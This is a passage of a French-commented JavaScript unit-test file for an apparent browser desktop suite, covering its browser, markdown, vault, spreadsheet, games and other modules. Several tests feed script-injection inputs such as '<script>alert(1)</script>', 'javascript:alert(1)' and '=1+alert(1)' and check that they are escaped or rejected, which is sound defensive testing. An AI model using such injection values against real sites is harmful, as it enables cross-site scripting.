import { test } from 'node:test';
import assert from 'node:assert/strict';
import { normalizeUrl, createHistory, historyPush, historyBack, historyForward, historyCurrent, createBookmarks, addBookmark, removeBookmark, hasBookmark, sanitizeBookmarks, HOME_URL, SEARCH_ENGINE } from '../src/core/browser.js';
import { createClipboard, copyText, pasteText, clipboardHistory, clearClipboard, sanitizeClipboard } from '../src/core/clipboard.js';
import { score, rank } from '../src/core/search.js';
import { normalizeCombo, eventToCombo, matches, shortcutList } from '../src/core/shortcuts.js';
import { isValidPin, newSalt, hashPin, verifyPin } from '../src/core/pin.js';
import { renderMarkdown } from '../src/core/markdown.js';
import { ZONES, formatInZone, zoneLabel } from '../src/core/timezones.js';
import { createRecent, addRecent, sanitizeRecent } from '../src/core/recent.js';
import { filterEntries, sortEntries, countByType } from '../src/core/filequery.js';

test('navigateur : normalizeUrl (url, domaine, IP, recherche, protocoles)', () => {
  assert.deepEqual(normalizeUrl('example.com'), { type: 'url', url: 'https://example.com/' });
  assert.deepEqual(normalizeUrl('https://example.com/a?b=1'), { type: 'url', url: 'https://example.com/a?b=1' });
  assert.deepEqual(normalizeUrl('http://localhost:8080/x'), { type: 'url', url: 'http://localhost:8080/x' });
  assert.deepEqual(normalizeUrl('192.168.1.1'), { type: 'url', url: 'http://192.168.1.1/' });
  assert.equal(normalizeUrl('bonjour le monde').type, 'search');
  assert.ok(normalizeUrl('bonjour le monde').url.startsWith(SEARCH_ENGINE));
  assert.ok(normalizeUrl('bonjour le monde').url.includes('bonjour%20le%20monde'));
  assert.deepEqual(normalizeUrl(HOME_URL), { type: 'internal', url: HOME_URL });
  assert.throws(() => normalizeUrl('ftp://x'), (e) => e.code === 'PROTOCOLE');
  assert.throws(() => normalizeUrl('   '), (e) => e.code === 'VIDE');
});

test('navigateur : historique avec retour/avant et troncature', () => {
  const h = createHistory();
  assert.equal(historyCurrent(h), null);
  historyPush(h, 'https://a'); historyPush(h, 'https://b'); historyPush(h, 'https://c');
  assert.equal(historyCurrent(h), 'https://c');
  assert.equal(historyBack(h), 'https://b');
  assert.equal(historyBack(h), 'https://a');
  assert.equal(historyBack(h), null);
  assert.equal(historyForward(h), 'https://b');
  historyPush(h, 'https://d');
  assert.equal(historyCurrent(h), 'https://d');
  assert.equal(historyForward(h), null, 'le forward est tronqué après un push');
  historyPush(h, 'https://d');
  assert.equal(h.stack.length, 3, 'pas de doublon consécutif');
  assert.equal(h.stack[h.stack.length - 1], 'https://d');
});

test('navigateur : favoris (doublons, suppression, assainissement)', () => {
  const bm = createBookmarks();
  assert.equal(addBookmark(bm, 'A', 'https://a'), true);
  assert.equal(addBookmark(bm, 'A bis', 'https://a'), false, 'doublon url refusé');
  addBookmark(bm, '', 'https://b');
  assert.equal(bm.list[0].name, 'https://b', 'nom vide → url');
  assert.equal(hasBookmark(bm, 'https://a'), true);
  assert.equal(removeBookmark(bm, 'https://a'), true);
  assert.equal(removeBookmark(bm, 'https://a'), false);
  const clean = sanitizeBookmarks([{ name: 'x', url: 'https://x' }, { url: 'javascript:alert(1)' }, { url: 'https://x' }, 'nope', { url: 'https://y', name: 'Y' }]);
  assert.deepEqual(clean.map((b) => b.url), ['https://x', 'https://y']);
});

test('presse-papiers : copie dédupliquée, ordre récent d\'abord, limite', () => {
  const c = createClipboard(3);
  copyText(c, 'a'); copyText(c, 'b'); copyText(c, 'a');
  assert.deepEqual(clipboardHistory(c), ['a', 'b']);
  copyText(c, 'c'); copyText(c, 'd');
  assert.deepEqual(clipboardHistory(c), ['d', 'c', 'a']);
  assert.equal(pasteText(c), 'd');
  assert.equal(pasteText(c, 2), 'a');
  assert.equal(pasteText(c, 99), null);
  assert.equal(copyText(c, ''), false);
  clearClipboard(c);
  assert.equal(clipboardHistory(c).length, 0);
  assert.deepEqual(sanitizeClipboard(['x', 5, 'y']), ['x', 'y']);
});

test('recherche : score par pertinence et rank', () => {
  assert.equal(score('', 'x'), 0);
  assert.equal(score('abc', 'abc'), 100);
  assert.equal(score('abc', 'abcdef'), 80);
  assert.equal(score('calc', 'Calculatrice'), 80, 'préfixe de mot');
  assert.equal(score('b', 'Bloc-notes'), 80, 'début de chaîne');
  assert.equal(score('not', 'Bloc-notes'), 65, 'mot commençant par');
  assert.equal(score('bn', 'Bloc-notes'), 30, 'acronyme');
  assert.equal(score('zzz', 'Calculatrice'), 0);
  const items = [
    { id: 'files', title: 'Explorateur', hint: 'fichiers' },
    { id: 'calculator', title: 'Calculatrice', hint: 'calculs', keywords: ['math'] },
    { id: 'notepad', title: 'Bloc-notes', hint: 'texte' }
  ];
  const r = rank('calc', items);
  assert.equal(r[0].id, 'calculator');
  assert.equal(rank('math', items)[0].id, 'calculator');
  assert.equal(rank('zzz', items).length, 0);
  assert.equal(rank('', items).length, 3, 'recherche vide = tout');
});

test('raccourcis : normalisation, matching d\'événements, liste', () => {
  assert.equal(normalizeCombo('control+alt+k'), 'Ctrl+Alt+K');
  assert.equal(normalizeCombo('Meta+ArrowLeft'), 'Meta+ArrowLeft');
  assert.equal(normalizeCombo('shift+a'), 'Shift+A');
  assert.equal(normalizeCombo(''), null);
  assert.equal(eventToCombo({ key: 'k', ctrlKey: true, altKey: true, shiftKey: false, metaKey: false }), 'Ctrl+Alt+K');
  assert.equal(eventToCombo({ key: 'Control', ctrlKey: true }), null, 'touche modificatrice seule = pas un raccourci');
  assert.ok(matches({ key: 'w', ctrlKey: true }, 'Ctrl+W'));
  assert.ok(!matches({ key: 'w', ctrlKey: true, shiftKey: true }, 'Ctrl+W'));
  assert.ok(shortcutList().length >= 10);
});

test('PIN : format, hachage salé, vérification', () => {
  assert.equal(isValidPin('1234'), true);
  assert.equal(isValidPin('12'), false);
  assert.equal(isValidPin('abcdefgh'), false);
  assert.equal(isValidPin('123456789'), false);
  const salt = newSalt();
  assert.ok(salt.length >= 8);
  const h = hashPin('4321', salt);
  assert.match(h, /^[0-9a-f]{32}$/);
  assert.equal(verifyPin('4321', salt, h), true);
  assert.equal(verifyPin('0000', salt, h), false);
  assert.equal(verifyPin('4321', salt, ''), true, 'pas de code défini = pas de verrouillage');
  assert.equal(hashPin('4321', salt), hashPin('4321', salt), 'déterministe');
  assert.notEqual(hashPin('4321', newSalt()), h, 'sel différent = hash différent');
  assert.throws(() => hashPin('12', salt), (e) => e.code === 'FORMAT');
});

test('markdown : rendu sûr (échappement XSS) et éléments', () => {
  const html = renderMarkdown('# Titre\n\nTexte **gras** et *italique* et `code`.\n\n- item 1\n- item 2\n\n[lien](https://example.com)\n\n```\n<code>\n```');
  assert.match(html, /<h1>Titre<\/h1>/);
  assert.match(html, /<strong>gras<\/strong>/);
  assert.match(html, /<em>italique<\/em>/);
  assert.match(html, /<code>code<\/code>/);
  assert.match(html, /<ul>\s*<li>item 1<\/li>/);
  assert.match(html, /<a href="https:\/\/example\.com"[^>]*>lien<\/a>/);
  assert.match(html, /<pre><code>&lt;code&gt;<\/code><\/pre>/);
  const xss = renderMarkdown('<script>alert(1)</script>\n\n[evil](javascript:alert(1))');
  assert.ok(!xss.includes('<script>'), 'script échappé');
  assert.ok(!xss.includes('href="javascript:'), 'lien javascript refusé');
  assert.equal(renderMarkdown(''), '');
});

test('fuseaux horaires : formatage via Intl', () => {
  const d = new Date(Date.UTC(2026, 0, 15, 12, 0, 0));
  assert.equal(formatInZone(d, 'Europe/Paris', true), '13:00');
  assert.equal(formatInZone(d, 'Asia/Tokyo', true), '21:00');
  assert.equal(formatInZone(d, 'zone/inconnue', true), '13:00', 'repli sur Paris');
  assert.equal(zoneLabel('Asia/Tokyo'), 'Tokyo');
  assert.ok(ZONES.length >= 8);
});

test('récents : dédup, ordre, plafond, assainissement', () => {
  const r = createRecent(3);
  addRecent(r, '/a.txt'); addRecent(r, '/b.txt'); addRecent(r, '/a.txt');
  assert.deepEqual(r.list, ['/a.txt', '/b.txt']);
  addRecent(r, '/c.txt'); addRecent(r, '/d.txt');
  assert.deepEqual(r.list, ['/d.txt', '/c.txt', '/a.txt']);
  addRecent(r, 'pas-un-chemin');
  assert.equal(r.list.length, 3);
  assert.deepEqual(sanitizeRecent(['/a', 'x', '/a', '/b'], 10), ['/a', '/b']);
});

test('filequery : filtre, tris, compte', () => {
  const entries = [
    { name: 'b.txt', type: 'file', size: 10, modifiedAt: 200 },
    { name: 'Dossier', type: 'dir', size: 0, modifiedAt: 300 },
    { name: 'a.txt', type: 'file', size: 5, modifiedAt: 100 },
    { name: '.cache', type: 'file', size: 1, modifiedAt: 400 }
  ];
  assert.deepEqual(filterEntries(entries, 'a').map((e) => e.name), ['a.txt', '.cache']);
  assert.deepEqual(filterEntries(entries, '').length, 4);
  assert.deepEqual(filterEntries(entries, 'zzz'), []);
  assert.deepEqual(sortEntries(entries, 'name').map((e) => e.name), ['Dossier', '.cache', 'a.txt', 'b.txt'], 'dossiers d\'abord puis nom');
  assert.deepEqual(sortEntries(entries, 'name', false).map((e) => e.name), ['Dossier', 'b.txt', 'a.txt', '.cache']);
  assert.deepEqual(sortEntries(entries, 'size', false).filter((e) => e.type === 'file').map((e) => e.name), ['b.txt', 'a.txt', '.cache']);
  assert.deepEqual(sortEntries(entries, 'date').filter((e) => e.type === 'file').map((e) => e.name), ['a.txt', 'b.txt', '.cache']);
  assert.deepEqual(countByType(entries), { files: 3, dirs: 1 });
});

import { createRoot, writeFile, exists, mkdir } from '../src/core/vfs.js';
import { loadJson, saveJson, removeJson, dataPath, DATA_DIR, walkFiles } from '../src/core/datastore.js';
import * as todo from '../src/core/todo.js';
import * as cal from '../src/core/calendar.js';
import * as contacts from '../src/core/contacts.js';
import * as pomo from '../src/core/pomodoro.js';
import * as units from '../src/core/units.js';
import * as currency from '../src/core/currency.js';
import * as devtools from '../src/core/devtools.js';
import * as pw from '../src/core/passwords.js';
import * as vault from '../src/core/vault.js';
import * as weather from '../src/core/weather.js';
import * as news from '../src/core/news.js';
import * as translator from '../src/core/translator.js';
import * as sheet from '../src/core/sheet.js';
import * as g2048 from '../src/core/g2048.js';
import * as snake from '../src/core/snake.js';
import * as hangman from '../src/core/hangman.js';
import * as audio from '../src/core/audio.js';
import * as images from '../src/core/images.js';

test('datastore : sauvegarde/chargement JSON dans le VFS, repli, walkFiles', () => {
  const root = createRoot();
  assert.deepEqual(loadJson(root, 'todo', { items: [] }), { items: [] });
  saveJson(root, 'todo', { items: [{ id: 'a', text: 'x', done: false }] });
  assert.ok(exists(root, dataPath('todo')));
  assert.equal(loadJson(root, 'todo', null).items[0].text, 'x');
  writeFile(root, dataPath('bad'), '{oops');
  assert.deepEqual(loadJson(root, 'bad', 'fallback'), 'fallback');
  removeJson(root, 'todo');
  assert.ok(!exists(root, dataPath('todo')));
  assert.equal(dataPath('Mon App!'), `${DATA_DIR}/Mon_App_.json`);
  mkdir(root, '/Documents', { recursive: true });
  writeFile(root, '/Documents/a.txt', 'hello');
  mkdir(root, '/Images', { recursive: true });
  writeFile(root, '/Images/p.png', 'data:image/png;base64,x');
  const all = walkFiles(root);
  assert.ok(all.some((f) => f.path === '/Documents/a.txt'));
  assert.ok(all.some((f) => f.path === '/Images/p.png'));
});

test('todo : CRUD, dédoublonnage, compteurs', () => {
  let s = { items: [] };
  const r1 = todo.addTodo(s, '  Acheter du pain  ', 1000);
  s = r1.store;
  assert.equal(s.items[0].text, 'Acheter du pain');
  assert.throws(() => todo.addTodo(s, '   '), /vide/i);
  s = todo.addTodo(s, 'Deuxi', 2000).store;
  s = todo.toggleTodo(s, s.items[1].id);
  assert.deepEqual(todo.counts(s), { total: 2, done: 1, active: 1 });
  s = todo.removeTodo(s, s.items[1].id);
  assert.equal(todo.counts(s).total, 1);
  s = todo.toggleTodo(s, s.items[0].id);
  s = todo.clearDone(s);
  assert.equal(todo.counts(s).total, 0);
  const dirty = todo.sanitizeTodos({ items: [{ id: 'a', text: 'ok' }, { id: 'a', text: 'doublon' }, { text: 'sans id' }, 'x', { id: 'b', text: 'ok2', done: 1 }] });
  assert.equal(dirty.items.length, 2);
  assert.equal(dirty.items[1].done, true);
});

test('calendrier : grille du mois, ISO, événements', () => {
  const g = cal.monthGrid(2026, 11);
  assert.equal(g.length, 6);
  assert.equal(g[0].length, 7);
  assert.equal(g[0][0].iso, '2026-11-30', 'semaine commençant lundi 30 nov');
  assert.equal(g[0][1].iso, '2026-12-01', '1er décembre = mardi');
  assert.ok(g[0][1].inMonth && !g[0][0].inMonth);
  assert.equal(cal.toISODate(new Date(2026, 0, 5)), '2026-01-05');
  assert.equal(cal.isISODate('2026-02-29'), false);
  assert.equal(cal.isISODate('2028-02-29'), true);
  let ev = {};
  ev = cal.addEvent(ev, '2026-12-01', 'Noël soon');
  ev = cal.addEvent(ev, '2026-12-01', '  espaces  ');
  assert.deepEqual(cal.eventsOn(ev, '2026-12-01'), ['Noël soon', 'espaces']);
  ev = cal.removeEvent(ev, '2026-12-01', 0);
  assert.deepEqual(cal.eventsOn(ev, '2026-12-01'), ['espaces']);
  assert.throws(() => cal.addEvent(ev, 'pas-une-date', 'x'));
  assert.deepEqual(cal.sanitizeEvents({ '2026-12-01': ['a', 5, ''], bad: ['x'] }), { '2026-12-01': ['a', '5'] });
  assert.deepEqual(cal.eventDays(ev), ['2026-12-01']);
});

test('contacts : sanitize, recherche, tri, upsert/remove, initiales', () => {
  let list = [];
  list = contacts.upsertContact(list, { id: '', name: '  Alice Martin ', phone: '0601', email: 'alice@example.com', note: 'VIP' }, 1000);
  assert.equal(list.length, 1);
  assert.ok(list[0].id.startsWith('c'));
  assert.throws(() => contacts.upsertContact(list, { name: 'X', email: 'pas-un-email' }));
  assert.throws(() => contacts.upsertContact(list, { name: '' }));
  list = contacts.upsertContact(list, { id: list[0].id, name: 'Alice Martin', phone: '0602', email: '', note: '' });
  assert.equal(list.length, 1);
  assert.equal(list[0].phone, '0602');
  list = contacts.upsertContact(list, { id: 'b', name: 'Bob', phone: '', email: '', note: 'ami' });
  assert.equal(contacts.searchContacts(list, 'VIP').length, 0, 'note mise à jour');
  assert.equal(contacts.searchContacts(list, 'bob').length, 1);
  assert.equal(contacts.searchContacts(list, '').length, 2);
  assert.equal(contacts.sortContacts(list)[0].name, 'Alice Martin');
  assert.equal(contacts.removeContact(list, list[0].id).length, 1);
  assert.equal(contacts.initials('jean dupont'), 'JD');
  assert.equal(contacts.initials(''), '?');
});

test('pomodoro : cycle complet work→short→long→work, pause, reset, horloge', () => {
  let s = pomo.createSession({ work: 25, short: 5, long: 15, cycles: 2 });
  assert.equal(s.remaining, 25 * 60);
  assert.equal(pomo.formatClock(754), '12:34');
  pomo.start(s, 1000);
  assert.equal(s.running, true);
  let r = pomo.tick(s, 1000 + 10 * 1000);
  assert.equal(r.event, null);
  assert.equal(pomo.remaining(s, 1000 + 10 * 1000), 25 * 60 - 10);
  r = pomo.tick(s, 1000 + 25 * 60 * 1000);
  assert.equal(r.event, 'work-done');
  assert.equal(s.phase, 'short');
  assert.equal(s.completed, 1);
  r = pomo.tick(s, 1000 + (25 * 60 + 5 * 60) * 1000);
  assert.equal(r.event, 'break-done');
  assert.equal(s.phase, 'work');
  assert.equal(s.cycle, 2, 'cycle incrémenté après la pause courte');
  pomo.tick(s, 1000 + (25 * 60 + 5 * 60 + 25 * 60) * 1000);
  assert.equal(s.phase, 'long', 'dernier cycle → long break');
  pomo.tick(s, 1000 + (25 * 60 + 5 * 60 + 25 * 60 + 15 * 60) * 1000);
  assert.equal(s.phase, 'work');
  assert.equal(s.cycle, 1, 'cycle remis à 1 après la long break');
  pomo.pause(s, Date.now());
  assert.equal(s.running, false);
  pomo.reset(s);
  assert.equal(s.phase, 'work');
  assert.equal(pomo.progress(s, Date.now()), 0);
  const s2 = pomo.sanitizeSession({ work: 9999, cycles: -3, phase: 'x' });
  assert.equal(s2.work, 120);
  assert.equal(s2.cycles, 1);
  assert.equal(s2.phase, 'work');
});

test('units : conversions linéaires, température, erreurs, formatage', () => {
  assert.equal(units.convert(1, 'km', 'm', 'longueur'), 1000);
  assert.equal(units.convert(1000, 'mm', 'm', 'longueur'), 1);
  assert.ok(Math.abs(units.convert(1, 'kg', 'g', 'masse') - 1000) < 1e-9);
  assert.ok(Math.abs(units.convert(1, 'Go', 'Mo', 'donnees') - 1024) < 1e-9);
  assert.ok(Math.abs(units.convert(0, 'C', 'F', 'temperature') - 32) < 1e-9);
  assert.ok(Math.abs(units.convert(100, 'C', 'F', 'temperature') - 212) < 1e-9);
  assert.ok(Math.abs(units.convert(273.15, 'K', 'C', 'temperature')) < 1e-9);
  assert.ok(Math.abs(units.convert(36, 'kmh', 'ms', 'vitesse') - 10) < 1e-9);
  assert.throws(() => units.convert('abc', 'm', 'km', 'longueur'));
  assert.throws(() => units.convert(1, 'm', 'km', 'inconnue'));
  assert.throws(() => units.convert(1, 'm', 'xx', 'longueur'));
  assert.ok(units.listCategories().some((c) => c.id === 'temperature'));
  assert.equal(units.formatResult(1.23456789), '1.234568');
  assert.equal(units.formatResult(1e12), '1.0000e+12');
});

test('currency : conversion via taux, fallback, formatage', () => {
  const rates = currency.sanitizeRates({ rates: { EUR: 1, USD: 1.1, MAD: 10.8 }, at: 123 });
  assert.ok(Math.abs(currency.convert(110, 'USD', 'EUR', rates) - 100) < 1e-9);
  assert.ok(Math.abs(currency.convert(100, 'EUR', 'MAD', rates) - 1080) < 1e-9);
  const fb = currency.sanitizeRates(null);
  assert.equal(fb.rates.EUR, 1);
  assert.ok(fb.offline);
  assert.ok(currency.convert(1, 'EUR', 'USD', fb) > 0);
  assert.throws(() => currency.convert(1, 'EUR', 'XXX', fb));
  assert.throws(() => currency.convert('abc', 'EUR', 'USD', fb));
  assert.match(currency.formatMoney(1234.5, 'EUR'), /^1.234,50 EUR$/);
  assert.ok(currency.CURRENCIES.some((c) => c.code === 'MAD'));
});

test('devtools : base64 UTF-8, URL, JSON, timestamps, uuid, sha256, diff', async () => {
  const s = 'Héllo 🌍 & <tag>';
  assert.equal(devtools.b64Decode(devtools.b64Encode(s)), s);
  assert.equal(devtools.urlEncode('a b&c='), 'a%20b%26c%3D');
  assert.equal(devtools.urlDecode('a%20b%26c%3D'), 'a b&c=');
  assert.throws(() => devtools.urlDecode('%zz'));
  assert.equal(devtools.jsonFormat('{"a":1,"b":[2,3]}'), '{\n  "a": 1,\n  "b": [\n    2,\n    3\n  ]\n}');
  assert.throws(() => devtools.jsonFormat('{bad'));
  assert.equal(devtools.tsToDate(0), '1970-01-01T00:00:00.000Z');
  assert.equal(devtools.dateToTs('1970-01-01T00:00:00.000Z'), 0);
  assert.throws(() => devtools.dateToTs('nimp'));
  assert.match(devtools.uuid(), /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/);
  const h = await devtools.sha256Hex('abc');
  assert.equal(h, 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
  const d = devtools.diffLines('a\nb\nc', 'a\nx\nc');
  assert.deepEqual(d.map((l) => l.type), ['same', 'del', 'add', 'same']);
  assert.equal(d[1].text, 'b');
  assert.equal(d[2].text, 'x');
});

test('passwords : génération déterministe, garantie de jeux, entropie, force', () => {
  let i = 0;
  const seq = [0.1, 0.5, 0.9, 0.2, 0.7, 0.3, 0.8, 0.4, 0.6, 0.05, 0.95, 0.15, 0.85, 0.25, 0.75, 0.35, 0.65, 0.45];
  const rng = () => seq[i++ % seq.length];
  const p = pw.generatePassword({ length: 12, symbols: true }, rng);
  assert.equal(p.length, 12);
  assert.match(p, /[a-z]/);
  assert.match(p, /[A-Z]/);
  assert.match(p, /[0-9]/);
  assert.match(p, /[!@#$%^&*()\-_=+\[\]{};:,.?/~]/);
  const p2 = pw.generatePassword({ length: 8, upper: false, symbols: false, digits: false });
  assert.match(p2, /^[a-z]{8}$/);
  const e = pw.entropyBits({ length: 16 });
  assert.ok(e > 90, `entropie 16 car. ~${Math.round(e)} bits`);
  assert.equal(pw.strengthLabel(30), 'Faible');
  assert.equal(pw.strengthLabel(50), 'Moyen');
  assert.equal(pw.strengthLabel(75), 'Bon');
  assert.equal(pw.strengthLabel(100), 'Très fort');
  assert.equal(pw.sanitizeOptions({}).length, 16);
});

test('vault : chiffrement AES-GCM roundtrip, mauvais mot de passe, sanitize', async () => {
  const entries = vault.sanitizeEntries([{ id: '1', title: 'GitHub', user: 'moi', pass: 'secret', url: 'https://github.com', note: '' }, { id: '1', title: 'doublon' }, { title: 'sans id' }]);
  assert.equal(entries.length, 1);
  const env = await vault.encryptJson('mon-master-password', { items: entries });
  assert.ok(vault.isVaultEnvelope(env));
  assert.equal(env.alg, 'AES-256-GCM');
  const back = await vault.decryptJson('mon-master-password', env);
  assert.equal(back.items[0].pass, 'secret');
  await assert.rejects(() => vault.decryptJson('mauvais', env));
  assert.ok(!vault.isVaultEnvelope({ v: 1 }));
  assert.ok(vault.nextEntryId().startsWith('e'));
});

test('weather : WMO, géocodage, prévisions, urls', () => {
  assert.deepEqual(weather.wmoInfo(0), ['☀️', 'Ciel dégagé']);
  assert.equal(weather.wmoInfo(999)[1], 'Conditions inconnues');
  const geo = weather.parseGeocode({ results: [{ name: 'Paris', country: 'France', admin1: 'IDF', latitude: 48.85, longitude: 2.35 }, { name: 'X', latitude: 'bad' }] });
  assert.equal(geo.length, 1);
  assert.equal(geo[0].label, 'Paris, IDF, France');
  const f = weather.parseForecast({
    current: { temperature_2m: 12.5, weathercode: 3, wind_speed_10m: 14, relative_humidity_2m: 70, time: '2026-12-01T12:00' },
    daily: { time: ['2026-12-01', '2026-12-02'], temperature_2m_max: [15, 16], temperature_2m_min: [5, 6], weathercode: [3, 61], precipitation_probability_max: [10, 80] }
  });
  assert.equal(f.current.temp, 12.5);
  assert.equal(f.daily[1].code, 61);
  assert.equal(f.daily[1].precip, 80);
  assert.equal(weather.parseForecast({}), null);
  assert.ok(weather.geocodeUrl('Paris 11').includes('name=Paris%2011'));
  assert.ok(weather.forecastUrl(48.85, 2.35).includes('latitude=48.85'));
  assert.equal(weather.sanitizeCityName('  New   York '), 'New York');
});

test('news : parsing RSS (CDATA, entités, dedupe), flux jina', () => {
  const xml = `<?xml version="1.0"?><rss><channel><title>t</title>
  <item><title><![CDATA[Article <b>1</b>]]></title><link>https://exemple.com/a1</link><pubDate>Mon, 01 Dec 2026 10:00:00 GMT</pubDate><description><![CDATA[Desc &amp; suite]]></description></item>
  <item><title>Article 2</title><link>https://exemple.com/a2</link><description>plain</description></item>
  <item><title>Doublon</title><link>https://exemple.com/a1</link></item>
  <item><title>Pas de lien</title></item>
  </channel></rss>`;
  const items = news.parseRssItems(xml);
  assert.equal(items.length, 2);
  assert.equal(items[0].title, 'Article 1');
  assert.equal(items[0].desc, 'Desc & suite');
  assert.equal(items[1].link, 'https://exemple.com/a2');
  assert.ok(news.FEEDS.length >= 5);
  assert.ok(news.FEEDS.every((f) => /^https:\/\//.test(f.url)));
  const j = news.parseJinaFeed('[Article Jina](https://site.fr/news/1)\nPetit résumé…\n[nav](https://r.jina.ai/x)');
  assert.equal(j.length, 1);
  assert.equal(j[0].link, 'https://site.fr/news/1');
  assert.match(j[0].desc, /Petit résumé/);
  assert.ok(news.rssViaReader('https://x.fr/rss').startsWith('https://r.jina.ai/'));
});

test('translator : urls MyMemory, paires de langues, parsing', () => {
  assert.ok(translator.buildUrl('bonjour', 'fr', 'en').includes('langpair=fr%7Cen'));
  assert.ok(translator.buildUrl('hello', 'auto', 'fr').includes('langpair=auto%7Cfr'));
  assert.throws(() => translator.buildUrl('x', 'xx', 'en'));
  const r = translator.parseMyMemory({ responseStatus: 200, responseData: { translatedText: 'hello', detectedLanguage: { language: 'fr' } } });
  assert.equal(r.text, 'hello');
  assert.equal(r.detected, 'fr');
  assert.throws(() => translator.parseMyMemory({ responseStatus: 429, responseData: {} }));
  assert.throws(() => translator.parseMyMemory({ responseStatus: 200, responseData: { translatedText: '' } }));
  assert.equal(translator.langLabel('fr'), 'Français');
  assert.ok(translator.isValidLang('auto'));
});

test('sheet : refs, formules (SUM/plage/AVG/MIN/MAX/COUNT/arithmétique), cycles, CSV', () => {
  assert.equal(sheet.colName(1), 'A');
  assert.equal(sheet.colName(26), 'Z');
  assert.equal(sheet.colName(27), 'AA');
  assert.deepEqual(sheet.refToRC('B12'), { c: 2, r: 12 });
  assert.equal(sheet.rcToRef(12, 2), 'B12');
  assert.equal(sheet.refToRC('!!'), null);
  const g = sheet.createGrid(10, 5);
  sheet.setCell(g, 'A1', '10');
  sheet.setCell(g, 'A2', '20');
  sheet.setCell(g, 'A3', '30');
  sheet.setCell(g, 'B1', '=SUM(A1:A3)');
  assert.equal(sheet.getValue(g, 'B1'), 60);
  sheet.setCell(g, 'B2', '=AVERAGE(A1:A3)');
  assert.equal(sheet.getValue(g, 'B2'), 20);
  sheet.setCell(g, 'B3', '=MAX(A1:A3)');
  assert.equal(sheet.getValue(g, 'B3'), 30);
  sheet.setCell(g, 'C2', '=A1*2+3');
  assert.equal(sheet.getValue(g, 'C2'), 23, 'arithmétique avec refs');
  sheet.setCell(g, 'B4', '=COUNT(A1:A3)');
  assert.equal(sheet.getValue(g, 'B4'), 3);
  sheet.setCell(g, 'B5', '=MIN(A1:A3)');
  assert.equal(sheet.getValue(g, 'B5'), 10);
  sheet.setCell(g, 'C1', '=B1+A1');
  assert.equal(sheet.getValue(g, 'C1'), 70);
  assert.equal(sheet.getValue(g, 'ZZ99'), '');
  sheet.setCell(g, 'D1', '=D1+1');
  assert.throws(() => sheet.getValue(g, 'D1'), /circulaire/i);
  sheet.setCell(g, 'D2', '=FOO(A1)');
  assert.throws(() => sheet.getValue(g, 'D2'), /inconnue/i);
  sheet.setCell(g, 'D3', '=1+alert(1)');
  assert.throws(() => sheet.getValue(g, 'D3'), /invalide/i);
  const csv = sheet.toCsv(g);
  assert.ok(csv.includes('10'));
  const g2 = sheet.parseCsv('a,b\n"x,y",2\n1,"he said ""hi"""');
  assert.equal(sheet.getRaw(g2, 'A1'), 'a');
  assert.equal(sheet.getRaw(g2, 'A2'), 'x,y');
  assert.equal(sheet.getRaw(g2, 'B2'), '2');
  assert.equal(sheet.getRaw(g2, 'A3'), '1');
  assert.equal(sheet.getRaw(g2, 'B3'), 'he said "hi"');
  assert.throws(() => sheet.setCell(g, 'A999', 'x'), /invalide/i);
});

test('2048 : coups, fusion, score, game over, victoire', () => {
  let seed = 42;
  const rng = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
  const s = g2048.newGame(4, rng);
  assert.equal(s.grid.flat().filter((v) => v !== 0).length, 2);
  const r = g2048.move(s, 'left', rng);
  assert.equal(typeof r.moved, 'boolean');
  assert.ok(r.gained >= 0);
  const g = { size: 4, grid: [[2, 2, 0, 0], [0, 0, 0, 0], [4, 4, 4, 4], [2, 0, 2, 0]], score: 0, won: false, over: false };
  const r2 = g2048.move(g, 'left', () => 0.99);
  assert.equal(r2.gained, 4 + 16 + 4);
  assert.deepEqual(g.grid[0], [4, 0, 0, 0]);
  assert.deepEqual(g.grid[2], [8, 8, 0, 0]);
  assert.equal(g.score, r2.gained);
  const full = { size: 2, grid: [[2, 4], [4, 2]], score: 0, won: false, over: false };
  assert.equal(g2048.canMove(full), false);
  const r3 = g2048.move(full, 'left', () => 0.5);
  assert.equal(r3.state.over, true);
  const w = { size: 2, grid: [[1024, 1024], [0, 0]], score: 0, won: false, over: false };
  g2048.move(w, 'left', () => 0.99);
  assert.equal(w.won, true);
  assert.throws(() => g2048.move(s, 'diagonal'), /direction/i);
});

test('snake v2 : pas, file d\u2019entr\u00e9es, croissance, mort mur/soi, nourriture libre', () => {
  let seed = 7;
  const rng = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed / 2147483648; };
  const s = snake.createGame(8, 8, rng);
  assert.equal(s.snake.length, 4, 'serpent de d\u00e9part = 4');
  assert.ok(s.food && !s.snake.some((p) => p.x === s.food.x && p.y === s.food.y), 'nourriture jamais sur le serpent');
  assert.equal(snake.queueDir(s, -1, 0), false, 'demi-tour refus\u00e9');
  assert.equal(snake.queueDir(s, 0, 1), true, 'changement accept\u00e9');
  snake.step(s);
  assert.deepEqual(s.dir, { x: 0, y: 1 }, 'file consomm\u00e9e');
  assert.equal(s.snake[0].y, s.snake[1].y + 1, 'a avanc\u00e9 vers le bas');
  assert.equal(s.alive, true);
  // mur -> mort
  const s2 = snake.createGame(4, 4, rng);
  s2.snake = [{ x: 3, y: 1 }, { x: 2, y: 1 }, { x: 1, y: 1 }, { x: 0, y: 1 }];
  s2.dir = { x: 1, y: 0 };
  s2.queue = [];
  s2.food = { x: 0, y: 3 };
  assert.ok(snake.step(s2).died, 'mur \u2192 mort');
  assert.equal(s2.alive, false);
  // manger -> grandi + score
  const s3 = snake.createGame(6, 6, () => 0);
  s3.snake = [{ x: 2, y: 2 }, { x: 1, y: 2 }, { x: 0, y: 2 }, { x: 0, y: 3 }];
  s3.dir = { x: 1, y: 0 };
  s3.queue = [];
  s3.food = { x: 3, y: 2 };
  const r3 = snake.step(s3, () => 0.5);
  assert.ok(r3.ate, 'a mang\u00e9');
  assert.equal(s3.snake.length, 5, 'a grandi');
  assert.equal(s3.score, snake.SCORE_FOOD);
  assert.ok(s3.food, 'nouvelle nourriture plac\u00e9e');
  // collision avec soi-m\u00eame (carr\u00e9)
  const s4 = snake.createGame(8, 8, () => 0.5);
  s4.snake = [{ x: 4, y: 4 }, { x: 5, y: 4 }, { x: 5, y: 5 }, { x: 4, y: 5 }, { x: 3, y: 5 }];
  s4.dir = { x: 0, y: 0 };
  s4.queue = [];
  s4.food = { x: 0, y: 0 };
  snake.queueDir(s4, 0, 1);
  assert.ok(snake.step(s4).died, 'collision avec son corps');
  // vitesse d\u00e9gressive
